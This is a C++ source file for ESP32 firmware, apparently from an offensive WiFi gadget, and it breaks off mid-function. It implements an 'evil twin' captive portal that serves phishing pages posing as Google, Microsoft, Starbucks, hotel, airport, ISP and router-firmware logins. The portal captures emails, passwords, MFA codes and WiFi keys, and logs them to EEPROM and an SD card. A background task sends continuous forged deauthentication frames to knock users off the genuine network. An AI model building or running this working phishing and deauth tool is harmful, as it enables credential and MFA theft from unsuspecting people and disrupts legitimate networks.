// ===========================================================================
// HailCat CaptivePortal - split out of wifi_attacks.cpp (Stage 4).
// Body is verbatim, including the namespace wrapper.
#include "wifi/wifi_common.h"
#include "wifi_attacks.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "skull_bg.h"
#include "nuke_icon.h"
#include "wardriving.h"
#include "gps_module.h"
#include "spi_manager.h"
#include "portal_pages.h"
#include <SD.h>
#include <Preferences.h>
#include <arduinoFFT.h>
#include "esp_bt.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// CAPTIVE PORTAL IMPLEMENTATION - GARMR-Style Evil Twin
// Multi-template credential harvesting with real-time CYD display
// Templates: WiFi, Google, Microsoft, Starbucks, Hotel, Airport
// Created: 2026-02-14
// ═══════════════════════════════════════════════════════════════════════════

namespace CaptivePortal {

#include "portal_pages.h"

// ═══════════════════════════════════════════════════════════════════════════
// EEPROM LAYOUT
// Addr 0-31:    SSID (32 bytes)
// Addr 32:      Template index (1 byte)
// Addr 33:      Credential count (1 byte)
// Addr 34-1313: Credentials (20 * 64 bytes)
// ═══════════════════════════════════════════════════════════════════════════

// EEPROM LAYOUT — Portal data starts at offset 512 to avoid collision
// with Settings struct (utils.cpp saves brightness, touch cal, etc at addr 0-23)
#define CP_EEPROM_SIZE 1832    // 512 (settings reserved) + 1320 (portal data)
#define SSID_ADDR 512          // was 0 — COLLIDED with Settings magic!
#define TMPL_ADDR 544          // was 32
#define COUNT_ADDR 545         // was 33
#define CRED_ADDR 546          // was 34
#define MAX_CREDS 20
#define CRED_SIZE 64

// ═══════════════════════════════════════════════════════════════════════════
// STATE VARIABLES
// ═══════════════════════════════════════════════════════════════════════════

static bool initialized = false;
static bool exitRequested = false;
static bool portalActive = false;

static char customSSID[32] = "FreeWiFi";
static const char* defaultSSID = "FreeWiFi";

// Background deauth — kicks clients off real AP onto our evil twin
static uint8_t targetBSSID[6] = {0};
static uint8_t targetChannel = 1;
static bool hasTarget = false;

// Core 0 Deauth Task — continuous aggressive deauth (replaces old timed burst)
static TaskHandle_t cpDeauthHandle = NULL;
static volatile bool cpDeauthRunning = false;
static volatile bool cpDeauthDone = false;
static volatile uint32_t cpDeauthCount = 0;
static volatile uint32_t cpDeauthSuccess = 0;
static volatile uint32_t cpDeauthFailStreak = 0;

static DNSServer dnsServer;
static WebServer server(80);

static Screen currentScreen = SCREEN_MAIN;
static PortalTemplate currentTemplate = TMPL_WIFI;
static String inputSSID = "";
static int credPage = 0;
static int totalClients = 0;
static int prevClientCount = 0;

// Multi-stage temp storage (last-one-wins for concurrent clients)
static char capturedEmail[32] = {0};

// Touch-release tracking (prevents held finger from firing multiple actions)
static bool waitForReleaseFlag = false;

// ═══════════════════════════════════════════════════════════════════════════
// KEYBOARD VARIABLES
// ═══════════════════════════════════════════════════════════════════════════

static bool keyboardActive = false;
static bool shiftActive = false;
static bool cursorState = false;
static unsigned long lastCursorToggle = 0;
static const int keyWidth = SCALE_W(22);
static const int keyHeight = SCALE_H(18);
static const int keySpacing = 2;
static const char* keyboardLower[] = {
    "1234567890",
    "qwertyuiop",
    "asdfghjkl^",
    "zxcvbnm_<-"
};
static const char* keyboardUpper[] = {
    "1234567890",
    "QWERTYUIOP",
    "ASDFGHJKL^",
    "ZXCVBNM_<-"
};
static const char** keyboardLayout = keyboardLower;

// ═══════════════════════════════════════════════════════════════════════════
// TERMINAL DISPLAY
// ═══════════════════════════════════════════════════════════════════════════

#define TERM_MAX_LINES 14
#define TERM_LINE_HEIGHT SCALE_H(13)
#define TERM_Y_START SCALE_Y(90)
#define TERM_Y_END SCALE_Y(272)
static String terminalBuffer[TERM_MAX_LINES];
static uint16_t colorBuffer[TERM_MAX_LINES];
static int lineCount = 0;

// ═══════════════════════════════════════════════════════════════════════════
// ICON BAR CONFIGURATION (6 icons)
// ═══════════════════════════════════════════════════════════════════════════

#define CP_ICON_SIZE 16
#define CP_ICON_NUM 6
static const int iconX[CP_ICON_NUM] = {10, SCALE_X(55), SCALE_X(100), SCALE_X(135), SCALE_X(175), SCALE_X(215)};
static const int iconY = ICON_BAR_Y;

// ═══════════════════════════════════════════════════════════════════════════
// FORWARD DECLARATIONS
// ═══════════════════════════════════════════════════════════════════════════

static void drawMainScreen();
static void drawIconBar();
static void drawHeader();
static void drawInfo();
static void drawTerminal();
static void drawStats();
static void drawButtonBar();
static void drawKeyboard();
static void handleKeyboard(int x, int y);
static void drawCredList();

// ═══════════════════════════════════════════════════════════════════════════
// AUTO-SSID-TO-TEMPLATE MATCHING
// ═══════════════════════════════════════════════════════════════════════════

static PortalTemplate autoSelectTemplate(const char* ssid) {
    String s = String(ssid);
    s.toLowerCase();

    if (s.indexOf("google") >= 0 || s.indexOf("workspace") >= 0) return TMPL_GOOGLE;
    if (s.indexOf("microsoft") >= 0 || s.indexOf("office") >= 0 ||
        s.indexOf("azure") >= 0 || s.indexOf("outlook") >= 0) return TMPL_MICROSOFT;
    if (s.indexOf("starbucks") >= 0 || s.indexOf("sbux") >= 0) return TMPL_STARBUCKS;
    if (s.indexOf("hotel") >= 0 || s.indexOf("marriott") >= 0 ||
        s.indexOf("hilton") >= 0 || s.indexOf("hyatt") >= 0) return TMPL_HOTEL;
    if (s.indexOf("airport") >= 0 || s.indexOf("terminal") >= 0 ||
        s.indexOf("airline") >= 0) return TMPL_AIRPORT;
    if (s.indexOf("att") >= 0 || s.indexOf("at&t") >= 0) return TMPL_ATT;
    if (s.indexOf("mcdonald") >= 0 || s.indexOf("mcdonalds") >= 0) return TMPL_MCDONALDS;
    if (s.indexOf("xfinity") >= 0 || s.indexOf("comcast") >= 0) return TMPL_XFINITY;
    if (s.indexOf("firmware") >= 0 || s.indexOf("update") >= 0 ||
        s.indexOf("router") >= 0 || s.indexOf("admin") >= 0) return TMPL_FIRMWARE_UPDATE;

    return TMPL_WIFI;
}

// Preset SSIDs per template — auto-set when cycling templates
static const char* const templateSSIDs[] = {
    "FreeWiFi",           // TMPL_WIFI
    "Google Guest",       // TMPL_GOOGLE
    "Microsoft WiFi",     // TMPL_MICROSOFT
    "Starbucks WiFi",     // TMPL_STARBUCKS
    "Hotel Guest WiFi",   // TMPL_HOTEL
    "Airport Free WiFi",  // TMPL_AIRPORT
    "ATT WiFi",           // TMPL_ATT
    "McDonald's WiFi",    // TMPL_MCDONALDS
    "Xfinity WiFi",       // TMPL_XFINITY
    "HomeNetwork",        // TMPL_FIRMWARE_UPDATE
    "HomeNetwork"         // TMPL_WIFI_RECONNECT
};

// ═══════════════════════════════════════════════════════════════════════════
// TEMPLATE PAGE SELECTION
// Returns PROGMEM pointer for template + stage combination
// ═══════════════════════════════════════════════════════════════════════════

static const char* getPortalPage(PortalTemplate tmpl, const char* stage) {
    // Multi-stage templates (Google/Microsoft)
    if (stage && strlen(stage) > 0) {
        if (strcmp(stage, "password") == 0) {
            if (tmpl == TMPL_GOOGLE) return portal_google_password;
            if (tmpl == TMPL_MICROSOFT) return portal_microsoft_password;
        } else if (strcmp(stage, "mfa") == 0) {
            if (tmpl == TMPL_GOOGLE) return portal_google_mfa;
            if (tmpl == TMPL_MICROSOFT) return portal_microsoft_mfa;
        }
    }

    // First stage / single-stage templates
    switch (tmpl) {
        case TMPL_WIFI:      return portal_wifi;
        case TMPL_GOOGLE:    return portal_google_email;
        case TMPL_MICROSOFT: return portal_microsoft_email;
        case TMPL_STARBUCKS: return portal_starbucks;
        case TMPL_HOTEL:     return portal_hotel;
        case TMPL_AIRPORT:   return portal_airport;
        case TMPL_ATT:       return portal_att;
        case TMPL_MCDONALDS: return portal_mcdonalds;
        case TMPL_XFINITY:          return portal_xfinity;
        case TMPL_FIRMWARE_UPDATE:  return portal_firmware_update;
        case TMPL_WIFI_RECONNECT:   return portal_wifi_reconnect;
        default:                    return portal_wifi;
    }
}

// Check if template supports multi-stage flow
static bool isMultiStage(PortalTemplate tmpl) {
    return (tmpl == TMPL_GOOGLE || tmpl == TMPL_MICROSOFT);
}

// ═══════════════════════════════════════════════════════════════════════════
// TERMINAL OUTPUT
// ═══════════════════════════════════════════════════════════════════════════

static void terminalPrint(String text, uint16_t color) {
    // Scroll up if buffer full
    if (lineCount >= TERM_MAX_LINES) {
        for (int i = 0; i < TERM_MAX_LINES - 1; i++) {
            terminalBuffer[i] = terminalBuffer[i + 1];
            colorBuffer[i] = colorBuffer[i + 1];
        }
        lineCount = TERM_MAX_LINES - 1;
    }

    terminalBuffer[lineCount] = text;
    colorBuffer[lineCount] = color;
    lineCount++;

    // Only redraw if on main screen
    if (currentScreen == SCREEN_MAIN || currentScreen == SCREEN_PORTAL_ACTIVE) {
        drawTerminal();
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// CREDENTIAL STORAGE
// ═══════════════════════════════════════════════════════════════════════════

static void saveCredential(const char* email, const char* password, const char* mfa) {
    Credential cred;
    memset(&cred, 0, sizeof(cred));
    if (email) strncpy(cred.email, email, 31);
    if (password) strncpy(cred.password, password, 23);
    if (mfa) strncpy(cred.mfa, mfa, 7);

    int count = EEPROM.read(COUNT_ADDR);
    if (count >= MAX_CREDS) count = MAX_CREDS - 1;  // Overwrite last if full

    int addr = CRED_ADDR + (count * CRED_SIZE);
    EEPROM.put(addr, cred);
    if (count < MAX_CREDS) count++;
    EEPROM.write(COUNT_ADDR, count);
    EEPROM.commit();

    // Append to SD card for persistent storage
    spiDeselect();
    bool sdOk = SD.begin(SD_CS);
    if (!sdOk) {
        SPI.begin(18, 19, 23, SD_CS);
        sdOk = SD.begin(SD_CS, SPI, 4000000);
    }
    if (sdOk) {
        File f = SD.open("/creds.txt", FILE_APPEND);
        if (f) {
            f.printf("%s | %s | %s | %s\n",
                     customSSID,
                     email ? email : "",
                     password ? password : "",
                     mfa ? mfa : "");
            f.close();
        }
        SD.end();
    }
    spiDeselect();

    #if CYD_DEBUG
    Serial.printf("[PORTAL] Saved cred: %s / %s / %s\n",
                  email ? email : "", password ? password : "", mfa ? mfa : "");
    #endif
}

// Update MFA field on most recent credential
static void updateLastCredMFA(const char* mfa) {
    int count = EEPROM.read(COUNT_ADDR);
    if (count <= 0 || count > MAX_CREDS) return;

    int addr = CRED_ADDR + ((count - 1) * CRED_SIZE);
    Credential cred;
    EEPROM.get(addr, cred);
    if (mfa) strncpy(cred.mfa, mfa, 7);
    EEPROM.put(addr, cred);
    EEPROM.commit();
}

// Save full PSK to SD card (no truncation — up to 63 chars)
static void savePSKtoSD(const char* psk) {
    spiDeselect();
    bool sdOk = SD.begin(SD_CS);
    if (!sdOk) {
        SPI.begin(18, 19, 23, SD_CS);
        sdOk = SD.begin(SD_CS, SPI, 4000000);
    }
    if (sdOk) {
        File f = SD.open("/creds.txt", FILE_APPEND);
        if (f) {
            f.printf("[PSK] %s | %s | %02X:%02X:%02X:%02X:%02X:%02X | CH%d\n",
                     customSSID,
                     psk,
                     targetBSSID[0], targetBSSID[1], targetBSSID[2],
                     targetBSSID[3], targetBSSID[4], targetBSSID[5],
                     targetChannel);
            f.close();
        }
        SD.end();
    }
    spiDeselect();
}

// ═══════════════════════════════════════════════════════════════════════════
// WEB HANDLERS
// ═══════════════════════════════════════════════════════════════════════════

static void handleRoot() {
    terminalPrint("[+] Client connected", HALEHOUND_MAGENTA);
    totalClients++;

    const char* page = getPortalPage(currentTemplate, NULL);
    String html = FPSTR(page);
    if (currentTemplate == TMPL_FIRMWARE_UPDATE || currentTemplate == TMPL_WIFI_RECONNECT) {
        html.replace("{{SSID}}", String(customSSID));
    }
    server.send(200, "text/html", html);
}

static void handleCapture() {
    // PSK capture — firmware update / wifi reconnect templates
    String psk = server.arg("psk");
    if (psk.length() > 0) {
        terminalPrint("[!!!] PSK CAPTURED: " + psk, HALEHOUND_HOTPINK);
        // EEPROM: email=SSID, password=truncated PSK, mfa="PSK" tag
        saveCredential(customSSID, psk.c_str(), "PSK");
        // SD card: full PSK (no truncation)
        savePSKtoSD(psk.c_str());
        String html = FPSTR(portal_success);
        server.send(200, "text/html", html);
        drawStats();
        return;
    }

    String stage = server.arg("stage");
    String email = server.arg("email");
    String password = server.arg("password");
    String mfaCode = server.arg("mfa_code");
    String room = server.arg("room");

    if (stage == "email") {
        // Multi-stage: email captured, serve password page
        email.toCharArray(capturedEmail, 32);
        terminalPrint("[!] EMAIL: " + email, HALEHOUND_HOTPINK);

        const char* page = getPortalPage(currentTemplate, "password");
        String html = FPSTR(page);
        html.replace("{{EMAIL}}", email);
        server.send(200, "text/html", html);
        drawStats();
        return;

    } else if (stage == "password") {
        // Multi-stage: password captured, serve MFA page
        terminalPrint("[!] PASS: " + password, HALEHOUND_HOTPINK);
        saveCredential(email.c_str(), password.c_str(), NULL);

        const char* page = getPortalPage(currentTemplate, "mfa");
        String html = FPSTR(page);
        html.replace("{{EMAIL}}", email);
        server.send(200, "text/html", html);
        drawStats();
        return;

    } else if (stage == "mfa") {
        // Multi-stage: MFA captured, serve success
        terminalPrint("[!] MFA: " + mfaCode, HALEHOUND_HOTPINK);
        updateLastCredMFA(mfaCode.c_str());

        String html = FPSTR(portal_success);
        server.send(200, "text/html", html);
        drawStats();
        return;

    } else {
        // Single-stage: all fields captured at once
        if (email.length() > 0) {
            terminalPrint("[!] EMAIL: " + email, HALEHOUND_HOTPINK);
        }
        if (password.length() > 0) {
            terminalPrint("[!] PASS: " + password, HALEHOUND_HOTPINK);
        }

        // Hotel template: store room in MFA field
        const char* extra = NULL;
        if (room.length() > 0) {
            terminalPrint("[!] ROOM: " + room, HALEHOUND_HOTPINK);
            extra = room.c_str();
        }

        saveCredential(email.c_str(), password.c_str(), extra);

        String html = FPSTR(portal_success);
        server.send(200, "text/html", html);
        drawStats();
        return;
    }
}

static void handleCaptive() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
}

static void handleSuccess() {
    String html = FPSTR(portal_success);
    server.send(200, "text/html", html);
}

static void setupWebHandlers() {
    server.on("/", HTTP_GET, handleRoot);
    server.on("/", HTTP_POST, handleRoot);
    server.on("/capture", HTTP_POST, handleCapture);
    server.on("/success", HTTP_GET, handleSuccess);
    // Captive portal detection endpoints
    server.on("/generate_204", HTTP_GET, handleCaptive);        // Android
    server.on("/hotspot-detect.html", HTTP_GET, handleCaptive); // Apple/iOS
    server.on("/ncsi.txt", HTTP_GET, handleCaptive);            // Windows
    server.on("/connecttest.txt", HTTP_GET, handleCaptive);     // Windows 10+
    server.onNotFound(handleCaptive);                           // Catch-all
}

// ═══════════════════════════════════════════════════════════════════════════
// PORTAL START/STOP
// ═══════════════════════════════════════════════════════════════════════════

// ───────────────────────────────────────────────────────────────────────────
// Core 0 Deauth Task — continuous aggressive deauth while portal is active
// Same proven architecture as Deauther dtTxTask (lines 1721-1768)
// ───────────────────────────────────────────────────────────────────────────
static void cpDeauthTask(void* param) {
    #if CYD_DEBUG
    Serial.println("[PORTAL] Core 0: Deauth task started");
    #endif

    // Deauth frame template — broadcast to all clients of target AP
    uint8_t deauthFrame[26] = {
        0xC0, 0x00,                         // Frame Control (Deauth)
        0x00, 0x00,                         // Duration
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (broadcast)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (AP BSSID)
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID
        0x00, 0x00,                         // Sequence
        0x07, 0x00                          // Reason: Class 3 frame
    };

    memcpy(deauthFrame + 10, targetBSSID, 6);
    memcpy(deauthFrame + 16, targetBSSID, 6);

    // Set channel once — doesn't change during portal operation
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);

    while (cpDeauthRunning) {
        // Heap safety — bail if dangerously low
        if (ESP.getFreeHeap() < 20000) {
            #if CYD_DEBUG
            Serial.println("[PORTAL] Core 0: HEAP LOW — stopping deauth task");
            #endif
            break;
        }

        // Consecutive failure recovery — re-set channel (DO NOT esp_wifi_stop/start
        // here! That kills the Evil Twin AP. The AP and deauth share the WiFi
        // subsystem — stopping WiFi murders the hotspot.)
        if (cpDeauthFailStreak > 10) {
            #if CYD_DEBUG
            Serial.println("[PORTAL] Core 0: 10+ failures — re-setting channel");
            #endif
            esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
            vTaskDelay(100 / portTICK_PERIOD_MS);
            cpDeauthFailStreak = 0;
        }

        // Send deauth burst — 10 frames per iteration
        for (int i = 0; i < 10 && cpDeauthRunning; i++) {
            esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
            cpDeauthCount++;
            if (res == ESP_OK) {
                cpDeauthSuccess++;
                cpDeauthFailStreak = 0;
            } else {
                cpDeauthFailStreak++;
            }
        }

        // Yield after burst to feed watchdog + let portal serve clients
        vTaskDelay(1);
    }

    #if CYD_DEBUG
    Serial.println("[PORTAL] Core 0: Deauth task exiting");
    #endif

    cpDeauthDone = true;
    cpDeauthHandle = NULL;
    vTaskDelete(NULL);
}

static void startCpDeauthTask() {
    cpDeauthDone = false;
    cpDeauthCount = 0;
    cpDeauthSuccess = 0;
    cpDeauthFailStreak = 0;
    cpDeauthRunning = true;
    xTaskCreatePinnedToCore(cpDeauthTask, "CpDeauthTX", 8192, NULL, 1, &cpDeauthHandle, 0);

    #if CYD_DEBUG
    Serial.printf("[PORTAL] Core 0 deauth task launched — CH: %d, BSSID: %02X:%02X:%02X:%02X:%02X:%02X\n",
                  targetChannel,
                  targetBSSID[0], targetBSSID[1], targetBSSID[2],
                  targetBSSID[3], targetBSSID[4], targetBSSID[5]);
    #endif
}

static void stopCpDeauthTask() {
    cpDeauthRunning = false;

    if (cpDeauthHandle) {
        unsigned long waitStart = millis();
        while (!cpDeauthDone && (millis() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        cpDeauthHandle = NULL;
    }

    #if CYD_DEBUG
    Serial.printf("[PORTAL] Core 0 deauth task stopped — %u sent, %u success\n",
                  (unsigned)cpDeauthCount, (unsigned)cpDeauthSuccess);
    #endif
}

void startPortal() {
    if (portalActive) return;

    // Template already set by user via arrows or auto-detected via saveSSID()
    // Do NOT override here — respect manual selection

    // Quick scan for real AP — get BSSID + channel for background deauth
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);
    int n = WiFi.scanNetworks(false, true);
    hasTarget = false;
    for (int i = 0; i < n; i++) {
        if (strcasecmp(WiFi.SSID(i).c_str(), customSSID) == 0) {
            memcpy(targetBSSID, WiFi.BSSID(i), 6);
            targetChannel = WiFi.channel(i);
            hasTarget = true;
            Serial.printf("[PORTAL] Real AP found: %02X:%02X:%02X:%02X:%02X:%02X ch=%d\n",
                          targetBSSID[0], targetBSSID[1], targetBSSID[2],
                          targetBSSID[3], targetBSSID[4], targetBSSID[5], targetChannel);
            break;
        }
    }
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    delay(50);

    // Start evil twin — APSTA mode required for deauth frame injection
    uint8_t ch = hasTarget ? targetChannel : 1;
    WiFi.mode(WIFI_AP_STA);
    WiFi.softAP(customSSID, NULL, ch);  // Open AP on target's channel

    esp_wifi_set_max_tx_power(82);  // Max TX power
    esp_wifi_set_ps(WIFI_PS_NONE);  // No power save

    dnsServer.setErrorReplyCode(DNSReplyCode::NoError);
    dnsServer.start(53, "*", WiFi.softAPIP());

    setupWebHandlers();
    server.begin();

    portalActive = true;
    currentScreen = SCREEN_PORTAL_ACTIVE;
    totalClients = 0;
    prevClientCount = 0;
    memset(capturedEmail, 0, sizeof(capturedEmail));

    // Launch Core 0 deauth task if real AP found
    if (hasTarget) {
        startCpDeauthTask();
    }

    terminalPrint("[*] EVIL TWIN ACTIVE", HALEHOUND_MAGENTA);
    terminalPrint("[*] SSID: " + String(customSSID), HALEHOUND_MAGENTA);
    terminalPrint("[*] IP: " + WiFi.softAPIP().toString(), HALEHOUND_MAGENTA);
    terminalPrint("[*] CH: " + String(ch), HALEHOUND_MAGENTA);
    terminalPrint("[*] Template: " + String(portalTemplateNames[currentTemplate]), HALEHOUND_HOTPINK);
    if (hasTarget) {
        terminalPrint("[*] CORE 0 DEAUTH ACTIVE", HALEHOUND_MAGENTA);
        terminalPrint("[*] Hammering real AP continuously...", HALEHOUND_MAGENTA);
    } else {
        terminalPrint("[!] Real AP not found — no deauth", HALEHOUND_GUNMETAL);
    }

    drawMainScreen();

    #if CYD_DEBUG
    Serial.printf("[PORTAL] Started: SSID=%s Template=%s Core0Deauth=%s\n",
                  customSSID, portalTemplateNames[currentTemplate],
                  hasTarget ? "ON" : "OFF");
    #endif
}

void stopPortal() {
    if (!portalActive) return;

    stopCpDeauthTask();
    hasTarget = false;
    server.close();
    dnsServer.stop();
    WiFi.softAPdisconnect(true);

    portalActive = false;
    currentScreen = SCREEN_MAIN;

    terminalPrint("[*] Portal STOPPED", HALEHOUND_HOTPINK);
    drawMainScreen();

    #if CYD_DEBUG
    Serial.println("[PORTAL] Stopped");
    #endif
}

// ═══════════════════════════════════════════════════════════════════════════
// EEPROM FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

void loadSSID() {
    String saved = "";
    for (int i = 0; i < 32; i++) {
        char c = EEPROM.read(SSID_ADDR + i);
        if (c == 0) break;
        if (c < 32 || c > 126) break;  // Invalid char guard
        saved += c;
    }
    if (saved.length() > 0) {
        saved.toCharArray(customSSID, 32);
    } else {
        strcpy(customSSID, defaultSSID);
    }
}

void saveSSID(const char* ssid) {
    EEPROM.begin(CP_EEPROM_SIZE);  // Ensure EEPROM is initialized (safe to call multiple times)
    for (int i = 0; i < 32; i++) {
        if (i < (int)strlen(ssid)) {
            EEPROM.write(SSID_ADDR + i, ssid[i]);
        } else {
            EEPROM.write(SSID_ADDR + i, 0);
        }
    }
    EEPROM.commit();
    strncpy(customSSID, ssid, 31);
    customSSID[31] = '\0';
    // NOTE: auto-select moved to keyboard handler only — template cycling
    // sets its own template, saveSSID should NOT override the user's choice
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: ICON BAR (y=20-36)
// back(x=10) | ssid/kbd(x=55) | <tmpl(x=100) | tmpl>(x=135) | play/stop(x=175) | creds(x=215)
// ═══════════════════════════════════════════════════════════════════════════

static void drawIconBar() {
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_DARK);

    // Back
    tft.drawBitmap(iconX[0], iconY, bitmap_icon_go_back, CP_ICON_SIZE, CP_ICON_SIZE, HALEHOUND_MAGENTA);
    // SSID keyboard
    tft.drawBitmap(iconX[1], iconY, bitmap_icon_dialog, CP_ICON_SIZE, CP_ICON_SIZE, HALEHOUND_MAGENTA);
    // Template left arrow
    tft.drawBitmap(iconX[2], iconY, bitmap_icon_LEFT, CP_ICON_SIZE, CP_ICON_SIZE, HALEHOUND_MAGENTA);
    // Template right arrow
    tft.drawBitmap(iconX[3], iconY, bitmap_icon_RIGHT, CP_ICON_SIZE, CP_ICON_SIZE, HALEHOUND_MAGENTA);
    // Start/Stop toggle (antenna = active indicator)
    uint16_t antennaColor = portalActive ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA;
    tft.drawBitmap(iconX[4], iconY, bitmap_icon_antenna, CP_ICON_SIZE, CP_ICON_SIZE, antennaColor);
    // Credentials list
    tft.drawBitmap(iconX[5], iconY, bitmap_icon_list, CP_ICON_SIZE, CP_ICON_SIZE, HALEHOUND_MAGENTA);

    // Separator line
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: HEADER (y=38-68) - "EVIL TWIN" glitch title + template badge
// ═══════════════════════════════════════════════════════════════════════════

static void drawHeader() {
    tft.fillRect(0, CONTENT_Y_START, SCREEN_WIDTH, SCALE_H(30), HALEHOUND_BLACK);

    // Title — StellaMystica with chromatic aberration
    drawGlitchText(SCALE_Y(55), "EVIL TWIN", fontStatus());

    // Template badge centered below title
    tft.setTextSize(1);
    const char* tmplName = portalTemplateNames[currentTemplate];
    int nameLen = strlen(tmplName);
    int badgeW = (nameLen * 6) + 8;

    // Center badges (including 3-STAGE if multi-stage)
    int totalW = badgeW;
    if (isMultiStage(currentTemplate)) totalW += SCALE_W(50);
    int badgeX = (SCREEN_WIDTH - totalW) / 2;
    int badgeY = SCALE_Y(59);

    if (isMultiStage(currentTemplate)) {
        tft.fillRoundRect(badgeX, badgeY, 44, 9, 2, HALEHOUND_VIOLET);
        tft.setTextColor(HALEHOUND_HOTPINK);
        tft.setCursor(badgeX + 3, badgeY + 1);
        tft.print("3-STAGE");
        badgeX += SCALE_W(50);
    }

    tft.fillRoundRect(badgeX, badgeY, badgeW, 9, 2, HALEHOUND_DARK);
    tft.drawRoundRect(badgeX, badgeY, badgeW, 9, 2, HALEHOUND_HOTPINK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(badgeX + 4, badgeY + 1);
    tft.print(tmplName);

    // Template index on right
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setCursor(SCREEN_WIDTH - SCALE_X(24), badgeY + 1);
    tft.printf("%d/%d", currentTemplate + 1, TMPL_COUNT);
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: INFO (y=69-89) - SSID in frame, status with indicator dot
// ═══════════════════════════════════════════════════════════════════════════

static void drawInfo() {
    int infoY = SCALE_Y(69);
    tft.fillRect(0, infoY, SCREEN_WIDTH, SCALE_H(21), HALEHOUND_BLACK);

    tft.setTextSize(1);

    // SSID in subtle rounded frame
    tft.drawRoundRect(3, infoY + 1, SCREEN_WIDTH - 6, SCALE_H(12), 2, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setCursor(8, infoY + 3);
    tft.print("AP:");
    tft.setTextColor(HALEHOUND_HOTPINK);
    String displaySSID = String(customSSID);
    int maxSSIDChars = (SCREEN_WIDTH > 240) ? 32 : 22;
    if ((int)displaySSID.length() > maxSSIDChars) displaySSID = displaySSID.substring(0, maxSSIDChars) + "..";
    tft.setCursor(SCALE_X(26), infoY + 3);
    tft.print(displaySSID);

    // Status line with indicator dot
    int statusY = SCALE_Y(83);
    if (portalActive) {
        tft.fillCircle(9, statusY + 3, 3, HALEHOUND_GREEN_OK);
        tft.setTextColor(HALEHOUND_GREEN_OK);
        tft.setCursor(16, statusY);
        tft.print("LIVE");

        int clients = WiFi.softAPgetStationNum();
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(SCALE_X(50), statusY);
        tft.printf("| Clients: %d", clients);
    } else {
        tft.drawCircle(9, statusY + 3, 3, HALEHOUND_PANEL);
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(16, statusY);
        tft.print("IDLE");
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: TERMINAL (y=90-272) - Live scrolling event/credential feed
// ═══════════════════════════════════════════════════════════════════════════

static void drawTerminal() {
    tft.fillRect(0, TERM_Y_START, SCREEN_WIDTH, TERM_Y_END - TERM_Y_START, HALEHOUND_BLACK);

    // Thin border around terminal area
    tft.drawRect(2, TERM_Y_START, SCREEN_WIDTH - 4, TERM_Y_END - TERM_Y_START, HALEHOUND_DARK);

    tft.setTextSize(1);
    for (int i = 0; i < lineCount && i < TERM_MAX_LINES; i++) {
        int yPos = TERM_Y_START + (i * TERM_LINE_HEIGHT);

        // Left gutter color marker
        tft.fillRect(3, yPos + 1, 2, TERM_LINE_HEIGHT - 2, colorBuffer[i]);

        // Text content
        tft.setTextColor(colorBuffer[i]);
        tft.setCursor(8, yPos + 2);

        // Truncate long lines for screen width (slightly narrower for border)
        String line = terminalBuffer[i];
        int maxChars = (SCREEN_WIDTH > 240) ? 50 : 37;
        if ((int)line.length() > maxChars) line = line.substring(0, maxChars);
        tft.print(line);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: STATS (y=273-282) - Total clients + creds captured
// ═══════════════════════════════════════════════════════════════════════════

static void drawStats() {
    int statsY = SCALE_Y(273);
    tft.fillRect(0, statsY, SCREEN_WIDTH, SCALE_H(10), HALEHOUND_BLACK);
    tft.drawLine(5, statsY, SCREEN_WIDTH - 5, statsY, HALEHOUND_DARK);

    int credCount = EEPROM.read(COUNT_ADDR);
    if (credCount > MAX_CREDS) credCount = 0;

    tft.setTextSize(1);
    int textY = statsY + 2;

    // Client count
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setCursor(5, textY);
    tft.print("Clients:");
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.printf(" %d", totalClients);

    // Separator
    tft.setTextColor(HALEHOUND_DARK);
    tft.setCursor(SCALE_X(90), textY);
    tft.print("|");

    // Cred count
    tft.setTextColor(HALEHOUND_GUNMETAL);
    tft.setCursor(SCALE_X(100), textY);
    tft.print("Creds:");
    tft.setTextColor(credCount > 0 ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL);
    tft.printf(" %d", credCount);

    // Template name on right
    tft.setTextColor(HALEHOUND_VIOLET);
    const char* tmplName = portalTemplateNames[currentTemplate];
    int nameLen = strlen(tmplName);
    tft.setCursor(SCREEN_WIDTH - (nameLen * 6) - 5, textY);
    tft.print(tmplName);
}

// ═══════════════════════════════════════════════════════════════════════════
// DISPLAY: BUTTON BAR (y=283-319) - BACK | START/STOP | CREDS
// ═══════════════════════════════════════════════════════════════════════════

static void drawButtonBar() {
    int btnY = SCALE_Y(290);
    int btnH = SCALE_H(24);
    int btnW = SCALE_W(70);
    int barTop = SCALE_Y(283);

    tft.fillRect(0, barTop, SCREEN_WIDTH, SCREEN_HEIGHT - barTop, HALEHOUND_BLACK);
